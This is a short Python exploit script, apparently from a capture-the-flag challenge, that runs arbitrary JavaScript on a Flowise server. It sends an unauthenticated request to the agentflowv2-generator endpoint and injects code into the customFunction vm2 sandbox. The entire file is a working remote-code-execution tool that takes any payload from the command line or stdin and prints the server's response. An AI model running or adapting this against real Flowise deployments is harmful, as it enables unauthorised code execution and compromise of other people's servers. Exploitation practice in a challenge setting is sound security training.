#!/usr/bin/env python3
"""Run arbitrary JS through the unauth agentflowv2-generator -> customFunction vm2 sandbox."""
import json, sys, urllib.request, os

HOST = os.environ.get("H", "flowise-current-f3c6701c637f.challs.yccyber.club")
URL = f"http://{HOST}/api/v1/agentflowv2-generator/generate"


def run(js: str, timeout: int = 40):
    body = json.dumps({
        "question": "x",
        "selectedChatModel": {"name": "customFunction", "inputs": {"javascriptFunction": js}},
    }).encode()
    req = urllib.request.Request(URL, data=body, headers={"Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return -1, repr(e)


if __name__ == "__main__":
    src = sys.stdin.read() if len(sys.argv) < 2 else sys.argv[1]
    code, out = run(src)
    print(code, out[:3000])
